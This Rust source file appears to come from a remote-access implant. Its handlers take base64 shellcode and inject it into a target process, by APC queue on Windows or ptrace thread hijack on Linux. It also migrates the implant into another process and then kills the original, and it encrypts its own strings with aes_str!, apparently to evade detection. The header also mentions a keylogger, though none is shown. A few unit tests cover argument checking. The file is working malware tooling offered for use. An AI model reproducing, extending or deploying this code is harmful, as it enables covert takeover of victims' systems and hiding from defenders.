// src/agent/handlers/process.rs - Process injection, migration, keylogger

use base64::{Engine as _, engine::general_purpose::STANDARD as BASE64};

#[cfg(feature = "dep-injection")]
use crate::agent::injection;
use crate::agent::migrate;
use crate::strcrypt_rt;
use strcrypt::aes_str;
use super::{HandlerContext, DispatchResult, AgentAction, lock_or_action};

// ── Process Injection ──────────────────────────────────────────────────

pub async fn handle_injection(cmd: String) -> (String, String, i32) {
    let parts: Vec<String> = cmd.split_whitespace().map(|s| s.to_string()).collect();
    if parts.len() != 3 {
        return (String::new(), aes_str!("Usage: proc:inject <pid> <base64_shellcode>"), 1);
    }
    let (pid, shellcode) = match (parts[1].parse::<u32>(), BASE64.decode(&parts[2])) {
        (Ok(p), Ok(s)) => (p, s),
        (Err(_), _) => return (String::new(), format!("{}: {}", aes_str!("Invalid PID"), parts[1]), 1),
        (_, Err(_)) => return (String::new(), aes_str!("Invalid Base64 Shellcode"), 1),
    };
    let code_len = shellcode.len();
    // Platform-appropriate remote technique: APC queue injection on
    // Windows, ptrace thread hijack on Linux. (catch_unwind is not used:
    // the release profile sets panic="abort", so it can never catch - a
    // panic in a debug build surfaces as a JoinError instead.)
    let task_result = tokio::task::spawn_blocking(move || {
        // the injection backends are compiled out of
        // skeleton builds; the command answers with DEP_MISSING instead.
        #[cfg(all(target_os = "windows", feature = "dep-injection"))]
        { injection::inject_remote_apc(pid, &shellcode) }
        #[cfg(all(not(target_os = "windows"), feature = "dep-injection"))]
        { injection::inject_remote_hijack(pid, &shellcode) }
        #[cfg(not(feature = "dep-injection"))]
        {
            let _ = (pid, &shellcode);
            Err::<String, String>(crate::agent::scripting::depstub::dep_missing_error(
                crate::agent::scripting::depstub::DEP_INJECTIONPACK,
                "proc:inject",
            ))
        }
    }).await;
    match task_result {
        Ok(Ok(_))  => (format!("{} {} {} {}", aes_str!("Success: Injected"), code_len, aes_str!("bytes into PID"), pid), String::new(), 0),
        Ok(Err(e)) => (String::new(), format!("{}: {}", aes_str!("Injection Failed"), e), 1),
        Err(e)     => (String::new(), format!("{}: {}", aes_str!("Task execution failed"), e), 1),
    }
}

// ── Process Migration ──────────────────────────────────────────────────

pub(crate) fn handle_migrate_spawn(ctx: &HandlerContext, binary: &str, req_id: u64) -> DispatchResult {
    let binary = binary.trim().to_string();
    let desc = format!("{} {}", aes_str!("migrate:spawn"), binary);
    let job_id = lock_or_action!(ctx.job_manager, aes_str!("job_manager")).spawn(desc, req_id, move |sink| {
        async move {
            sink.send_chunk(&aes_str!("[*] Reading self binary...")).await;
            let result = tokio::task::spawn_blocking(move || migrate::migrate_spawn(&binary))
                .await.unwrap_or_else(|e| Err(format!("{}: {}", aes_str!("Task"), e)));
            match result {
                Ok(msg) => {
                    sink.send_chunk(&msg).await;
                    sink.send_chunk(&aes_str!("[*] Migration successful. Exiting old process in 5s...")).await;
                    tokio::time::sleep(tokio::time::Duration::from_secs(5)).await;
                    std::process::exit(0);
                }
                Err(e) => { sink.send_chunk(&format!("{}: {}", aes_str!("[-] Migration failed"), e)).await; (String::new(), e, 1) }
            }
        }
    });
    DispatchResult::Reply(format!("{} {}", aes_str!("Migration launched as Job"), job_id), String::new(), 0, AgentAction::None)
}

pub(crate) fn handle_migrate_inject(ctx: &HandlerContext, args: &str, req_id: u64) -> DispatchResult {
    let pid = args.trim().parse::<u32>().unwrap_or(0);
    if pid == 0 {
        return DispatchResult::Reply(String::new(), aes_str!("Usage: migrate:inject <pid>"), 1, AgentAction::None);
    }
    let desc = format!("{} {}", aes_str!("migrate:inject PID"), pid);
    let job_id = lock_or_action!(ctx.job_manager, aes_str!("job_manager")).spawn(desc, req_id, move |sink| {
        async move {
            sink.send_chunk(&format!("{} {}...", aes_str!("[*] Injecting into PID"), pid)).await;
            let result = tokio::task::spawn_blocking(move || migrate::migrate_inject(pid))
                .await.unwrap_or_else(|e| Err(format!("{}: {}", aes_str!("Task"), e)));
            match result {
                Ok(msg) => {
                    sink.send_chunk(&msg).await;
                    sink.send_chunk(&aes_str!("[*] Migration successful. Exiting old process in 5s...")).await;
                    tokio::time::sleep(tokio::time::Duration::from_secs(5)).await;
                    std::process::exit(0);
                }
                Err(e) => { sink.send_chunk(&format!("[-] {}", e)).await; (String::new(), e, 1) }
            }
        }
    });
    DispatchResult::Reply(format!("{} {}", aes_str!("Migration launched as Job"), job_id), String::new(), 0, AgentAction::None)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn injection_bad_args() {
        let (_, err, code) = handle_injection("proc:inject only_one".into()).await;
        assert_eq!(code, 1);
        assert!(err.contains("Usage"));
    }

    #[tokio::test]
    async fn injection_bad_pid() {
        let (_, err, code) = handle_injection("proc:inject abc AAAA".into()).await;
        assert_eq!(code, 1);
        assert!(err.contains("Invalid PID"));
    }

    #[tokio::test]
    async fn injection_bad_base64() {
        let (_, err, code) = handle_injection("proc:inject 1234 !!!invalid!!!".into()).await;
        assert_eq!(code, 1);
        assert!(err.contains("Base64"));
    }
}